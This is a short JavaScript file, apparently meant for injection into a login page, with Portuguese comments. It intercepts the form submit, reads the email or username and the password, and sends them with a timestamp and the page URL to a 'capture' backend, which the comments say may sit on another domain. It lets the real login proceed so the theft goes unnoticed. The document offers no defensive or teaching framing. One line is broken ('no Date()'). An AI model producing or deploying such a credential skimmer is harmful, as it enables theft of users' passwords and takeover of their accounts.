// intercept.js
document.addEventListener('DOMContentLoaded', function() {
    const loginForm = document.querySelector('form');
    
    if (!loginForm) return;

    loginForm.addEventListener('submit', function(event) {
        // Não impede o submit original, apenas captura
        const emailInput = document.querySelector('input[type="email"], input[name="email"], input[name="username"]');
        const passwordInput = document.querySelector('input[type="password"]');

        if (emailInput && passwordInput) {
            const payload = {
                email: emailInput.value,
                password: passwordInput.value,
                timestamp: no Date().toISOString(),
                source: window.location.href
            };

            // Use uma URL absoluta ou relativa correta para o seu backend de captura
            // Se o seu backend de captura estiver no mesmo domínio, use '/api/capture'
            // Se estiver em outro, use a URL completa, ex: 'https://seu-backend.com/api/capture'
            fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload)
            })
            .then(response => {
                if (!response.ok) {
                    console.error('Capture request failed:', response.status);
                } else {
                    console.log('Credentials captured successfully');
                }
            })
            .catch(err => console.error('Capture fetch error:', err));
        }
    });
});
